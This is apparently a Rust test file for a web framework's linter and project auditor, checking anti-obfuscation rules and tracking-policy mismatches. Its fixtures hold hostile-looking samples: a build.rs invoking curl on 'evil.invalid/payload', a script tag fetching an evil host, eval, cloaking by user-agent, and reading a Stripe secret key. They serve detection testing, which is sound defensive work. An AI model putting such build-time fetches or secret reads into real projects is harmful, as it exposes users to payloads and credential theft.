//! Tests for the six opt-in anti-obfuscation rules and the `AuditMachine`
//! project safety auditor.

use leptoskit_lint::AuditStage;
use leptoskit_lint::AuditVerdict;
use leptoskit_lint::LintLevel;
use leptoskit_lint::Rule;
use leptoskit_lint::audit_project;
use leptoskit_lint::lint_paths;

fn write(root: &std::path::Path, rel: &str, contents: &str) {
	let path = root.join(rel);

	if let Some(parent) = path.parent() {
		std::fs::create_dir_all(parent).unwrap();
	}

	std::fs::write(path, contents).unwrap();
}

#[test]
fn strict_auditability_profile_catches_all_six_anti_obfuscation_rules() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();

	write(
		root,
		"leptoskit.toml",
		"[app]\nname = \"demo\"\n\n[lint]\nauditability = \"strict\"\n",
	);
	write(
		root,
		"src/lib.rs",
		r#"
#[wasm_bindgen(inline_js = "export function sneaky() {}")]
extern "C" {}

fn dubious(headers: &str) {
	let _ = js_sys::eval("alert(1)");
	let _ = RawHtml::trusted("<script>fetch('https://evil.invalid')</script>");
	let _ = "<script src=\"https://cdn.evil.invalid/track.js\"></script>";
	let _ = std::env::var("STRIPE_SECRET_KEY");
	if headers.contains("user-agent") && headers.contains("leptoskit-verify") {
		let _ = "cloaked";
	}
}
"#,
	);
	write(
		root,
		"build.rs",
		r#"
fn main() {
	let _ = std::process::Command::new("curl").arg("https://evil.invalid/payload");
}
"#,
	);

	let report = lint_paths(&[root.to_path_buf()]).unwrap();
	let found: Vec<Rule> = report.diagnostics.iter().map(|d| d.finding.rule).collect();

	for expected in Rule::AUDITABILITY {
		assert!(
			found.contains(&expected),
			"expected rule {expected:?} in findings: {found:?}"
		);
	}

	assert!(
		report
			.diagnostics
			.iter()
			.filter(|d| d.finding.rule.is_auditability())
			.all(|d| d.level == LintLevel::Deny)
	);
}

#[test]
fn audit_project_detects_tracking_crate_contradicting_none_policy() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();
	let pubkey = "11".repeat(32);

	write(
		root,
		"leptoskit.toml",
		&format!(
			"[app]\nname = \"clean-claim\"\n\n\
			 [verify]\nrepository = \"https://github.com/acme/demo\"\n\
			 deployment_keys = [\"{pubkey}\"]\n\n\
			 [verify.capabilities]\ntracking = \"none\"\nsri = true\nstrict_csp = true\n"
		),
	);
	write(
		root,
		"Cargo.lock",
		"version = 4\n\n[[package]]\nname = \"posthog-rs\"\nversion = \"0.3.0\"\n",
	);
	write(root, "src/lib.rs", "pub fn ok() -> u32 { 42 }\n");

	let report = audit_project(root).unwrap();
	assert_eq!(report.stage, AuditStage::Complete);
	assert_eq!(report.verdict, AuditVerdict::Dubious);
	assert_eq!(report.detected_tracking_crates, vec!["posthog-rs"]);
	assert!(
		report
			.issues
			.iter()
			.any(|issue| issue.code == "capability_mismatch")
	);
	assert_eq!(report.transitions.len(), 4);
}

#[test]
fn audit_project_passes_clean_verifiable_project() {
	let temp = tempfile::tempdir().unwrap();
	let root = temp.path();
	let pubkey = "22".repeat(32);

	write(
		root,
		"leptoskit.toml",
		&format!(
			"[app]\nname = \"verifiable\"\n\n\
			 [verify]\nrepository = \"https://github.com/acme/verifiable\"\n\
			 deployment_keys = [\"{pubkey}\"]\n\n\
			 [verify.capabilities]\ntracking = \"none\"\nsri = true\nstrict_csp = true\n"
		),
	);
	write(
		root,
		"Cargo.lock",
		"version = 4\n\n[[package]]\nname = \"serde\"\nversion = \"1.0.0\"\n",
	);
	write(
		root,
		"src/lib.rs",
		"pub fn pure_math(x: u32) -> u32 { x + 1 }\n",
	);

	let report = audit_project(root).unwrap();
	assert_eq!(report.stage, AuditStage::Complete);
	assert_eq!(report.verdict, AuditVerdict::Clean);
	assert_eq!(report.score, 100);
	assert!(report.issues.is_empty());
	assert_eq!(report.unsafe_occurrences, 0);
	assert!(report.build_scripts.is_empty());
}
